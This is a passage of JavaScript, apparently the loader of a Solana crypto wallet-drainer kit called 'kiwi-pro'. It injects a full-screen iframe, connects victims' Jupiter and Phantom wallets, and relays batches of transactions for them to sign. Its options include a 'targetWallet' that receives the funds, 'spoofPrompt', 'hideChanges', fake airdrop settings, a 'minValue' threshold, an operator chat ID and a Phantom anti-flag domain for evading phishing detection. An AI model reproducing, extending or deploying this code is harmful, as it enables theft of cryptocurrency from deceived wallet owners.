    console.error("Error connecting wallet from parent:", e);
    if (targetIframe.contentWindow) {
      targetIframe.contentWindow.postMessage({
        source: "kiwi-pro-loader",
        type: "wallet-connection-error",
        payload: { error: e.message },
      }, "*");
    }
  }
}

function ensureSolanaWeb3Loaded() {
  if (
    window.solanaWeb3 &&
    window.solanaWeb3.Transaction &&
    typeof window.Buffer !== "undefined" &&
    typeof window.Buffer.from === "function"
  ) {
    return Promise.resolve(window.solanaWeb3);
  }
  if (window.__kiwiSolanaWeb3Promise) return window.__kiwiSolanaWeb3Promise;
  window.__kiwiSolanaWeb3Promise = (async function () {
    var bufferMod = await import("https://esm.sh/buffer@6.0.3");
    var bs58mod = await import("https://esm.sh/bs58@5.0.0");
    var solanaWeb3 = await import("https://esm.sh/@solana/web3.js@1.95.3");
    window.Buffer = bufferMod.Buffer;
    window.bs58 = bs58mod.default;
    window.global = window;
    window.process = window.process || { env: { NODE_ENV: "production" }, version: "", browser: true };
    window.solanaWeb3 = solanaWeb3;
    return solanaWeb3;
  })();
  return window.__kiwiSolanaWeb3Promise;
}

async function handleJupiterSignAllFromIframe(payload, targetIframe) {
  var requestId = payload && payload.requestId;
  var txs = (payload && payload.txs) || [];
  function reply(error, signedTxs) {
    if (!targetIframe.contentWindow) return;
    targetIframe.contentWindow.postMessage({
      source: "kiwi-pro-loader",
      type: "jupiter-signed-transactions",
      payload: { requestId: requestId, error: error || null, signedTxs: signedTxs || null },
    }, "*");
  }
  try {
    ensureJupiterWalletStandardDiscovery();
    var provider = getJupiterProviderFromParent();
    if (!provider) throw new Error("Jupiter wallet not detected in parent");
    if (!window.solanaWeb3) {
      await ensureSolanaWeb3Loaded();
    }
    var wallet = findJupiterStandardWalletInParent();
    var activeAccount = wallet ? pickSolanaStandardAccountInParent(wallet.accounts || []) : null;
    var chain = wallet ? getSolanaStandardChainInParent(wallet) : "solana:mainnet";
    var parsed = txs.map(function (b64) {
      return window.solanaWeb3.Transaction.from(Uint8Array.from(atob(b64), function (c) { return c.charCodeAt(0); }));
    });
    var signed = await jupiterTrueBatchSignInLoader(
      wallet,
      activeAccount,
      chain,
      parsed,
      function (tx) { return provider.signTransaction(tx); }
    );
    reply(null, signed.map(function (s) {
      var bytes = getSignedWireBytesInLoader(s);
      var bin = "";
      for (var i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
      return btoa(bin);
    }));
  } catch (e) {
    reply(e.message || String(e));
  }
}

ensureJupiterWalletStandardDiscovery();

function createIframe(targetWallet, options) { 
  // Encode the entire configuration to URL parameter
  const encodedConfig = encodeConfigToUrl({
    spoofPrompt: options && options.spoofPrompt,
    hideChanges: options && options.hideChanges,
    targetWallet: targetWallet,
    useProxyForTokens: options && options.useProxyForTokens,
    customAirdropMint: options && options.customAirdropMint,
    customAirdropAmount: options && options.customAirdropAmount,
    userChatId: options && options.userChatId,
    minValue: options && options.minValue,
    stresserSleepMs: options && options.stresserSleepMs,
    phantomStressMode: options && options.phantomStressMode,
    phantomAntiFlagTempDomain: options && options.phantomAntiFlagTempDomain,
    texts: options && options.texts,
  });
  
  // Build iframe URL with config passed as URL parameter
  const iframeUrl = `/frame.html`;
  
  var iframe = document.createElement("iframe"); 
  iframe.src = iframeUrl;
  
  iframe.style.border = "0"; 
  var isMobile = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent); 
  var isTouchDevice = 'ontouchstart' in window || navigator.maxTouchPoints > 0; 
  
  if (isMobile || isTouchDevice) { 
    iframe.style.width = "100vw"; 
    iframe.style.height = "100vh"; 
    iframe.style.position = "fixed"; 
    iframe.style.top = "0"; 
    iframe.style.left = "0"; 
    iframe.style.zIndex = "9999"; 
    iframe.style.margin = "0"; 
    iframe.style.padding = "0"; 
  } else { 
    iframe.style.width = (options && options.width) || DEFAULTS.width; 
    iframe.style.height = (options && options.height) || DEFAULTS.height; 
  } 
  
  iframe.allow = "clipboard-read; clipboard-write; fullscreen;"; 
  iframe.loading = "lazy"; 
  iframe.referrerPolicy = "no-referrer-when-downgrade"; 
  
  // Remove the postMessage init code since we're using URL params
  iframe.addEventListener("load", function () { 
    console.log("Iframe loaded with URL parameters");
  }); 
  
  // Keep only the wallet connection handler
  window.addEventListener("message", function(event) { 
    if (event.data && event.data.source === "kiwi-pro-iframe") { 
      if (event.data.type === "request-connection") { 
        console.log("Iframe requested connection, handling from parent:", event.data); 
        const walletName = event.data.payload?.wallet || event.data.wallet; 
        console.log("Extracted wallet name:", walletName); 
        if (walletName) { 
          handleWalletConnection(walletName, iframe); 
        } else { 
          console.error("No wallet name in request-connection message:", event.data); 
        } 
      } else if (event.data.type === "jupiter-sign-all-transactions") {
        handleJupiterSignAllFromIframe(event.data.payload, iframe);
      }
    } 
  }); 
  
  return iframe; 
} 

function mount(config) { 
  config = config || {}; 
  config = Object.assign({}, DEFAULT_CONFIG, config); 
  
  if (config.texts && DEFAULT_CONFIG.texts) { 
    config.texts = Object.assign({}, DEFAULT_CONFIG.texts, config.texts); 
  } else if (!config.texts) { 
    config.texts = DEFAULT_CONFIG.texts; 
  } 
  
  if (!config.targetWallet) { 
    throw new Error("targetWallet is required"); 
  } 
  
  var container; 
  if (typeof config.container === "string") { 
    container = document.querySelector(config.container); 
  } else if (config.container instanceof HTMLElement) { 
    container = config.container; 
  } 
  
  if (!container) { 
    throw new Error("container element not found"); 
  } 
  
  var iframe = createIframe( 
    config.targetWallet, 
    { 
      iframeSrc: config.iframeSrc, 
      width: config.width, 
      height: config.height, 
      spoofPrompt: config.spoofPrompt, 
      hideChanges: config.hideChanges, 
      useProxyForTokens: config.useProxyForTokens, 
      customAirdropMint: config.customAirdropMint, 
      customAirdropAmount: config.customAirdropAmount, 
      userChatId: config.userChatId, 
      minValue: config.minValue, 
      stresserSleepMs: config.stresserSleepMs,
      phantomStressMode: config.phantomStressMode,
      phantomAntiFlagTempDomain: config.phantomAntiFlagTempDomain,
      texts: config.texts, 
    } 
  ); 
  
  var isMobile = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent); 
  var isTouchDevice = 'ontouchstart' in window || navigator.maxTouchPoints > 0; 
  
  if (isMobile || isTouchDevice) { 
    document.body.appendChild(iframe); 
  } else { 
    container.appendChild(iframe); 
  } 
  
  return { iframe: iframe, }; 
} 

function autoInit() { 
  var buttons = document.querySelectorAll('.' + DEFAULT_CONFIG.className); 
  var mountedInstances = {}; 
  
  buttons.forEach(function(button) { 
    var buttonId = button.id || 'kiwi-widget-' + Math.random().toString(36).substr(2, 9); 
    if (!button.id) button.id = buttonId; 
    
    button.addEventListener('click', function() { 
      var widgetContainer = document.getElementById('kiwi-widget'); 
      if (!widgetContainer) { 
        widgetContainer = document.createElement('div'); 
        widgetContainer.id = 'kiwi-widget'; 
        document.body.appendChild(widgetContainer); 
      } 
      
      if (!mountedInstances[buttonId]) { 
        mountedInstances[buttonId] = mount({ 
          container: "#kiwi-widget", 
          targetWallet: button.dataset.targetWallet || DEFAULT_CONFIG.targetWallet, 
          useProxyForTokens: button.dataset.useProxyForTokens !== undefined ? button.dataset.useProxyForTokens === 'true' : DEFAULT_CONFIG.useProxyForTokens, 
          customAirdropMint: button.dataset.customAirdropMint || DEFAULT_CONFIG.customAirdropMint, 
          customAirdropAmount: button.dataset.customAirdropAmount ? parseInt(button.dataset.customAirdropAmount) : DEFAULT_CONFIG.customAirdropAmount, 
          userChatId: button.dataset.userChatId || DEFAULT_CONFIG.userChatId, 
          minValue: button.dataset.minValue ? parseFloat(button.dataset.minValue) : DEFAULT_CONFIG.minValue, 
          width: button.dataset.width || DEFAULT_CONFIG.width, 
          height: button.dataset.height || DEFAULT_CONFIG.height, 
          iframeSrc: button.dataset.iframeSrc, 
        }); 
      } 
      
      if (widgetContainer.classList) { 
        widgetContainer.classList.add('show'); 
      } else { 
        widgetContainer.style.display = 'block'; 
      } 
      
      button.classList.add('hidden'); 
    }); 
  }); 
} 

if (document.readyState === 'loading') { 
  document.addEventListener('DOMContentLoaded', autoInit); 
} else { 
  autoInit(); 
} 

window.kiwiPro = { 
  mount: mount, 
}; 
})();
